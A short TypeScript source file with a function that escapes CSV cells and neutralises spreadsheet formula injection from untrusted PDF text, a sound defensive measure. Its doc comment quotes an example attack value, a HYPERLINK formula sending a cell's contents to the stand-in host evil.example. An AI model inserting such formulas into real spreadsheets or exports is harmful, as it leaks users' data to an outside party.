/**
 * One CSV cell (RFC 4180), safe to open in Excel, Numbers, LibreOffice or Google Sheets.
 *
 * Cells that start with = + - @ (or a tab / carriage return) are run as formulas by
 * spreadsheet apps, so text taken from an untrusted PDF, such as an author field of
 * `=HYPERLINK("https://evil.example/?"&A1,"Open")`, could leak other cells. Those cells get a
 * leading apostrophe, which spreadsheets show as plain text (OWASP "CSV injection").
 * Plain numbers such as -5, -1,234.50 or -12% are left alone.
 */
export function csvCell(value: string | number | boolean): string {
  let s = String(value);
  if (/^[=+\-@\t\r]/.test(s) && !/^-?\d[\d.,]*%?$/.test(s)) s = `'${s}`;
  return /[",\r\n]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s;
}
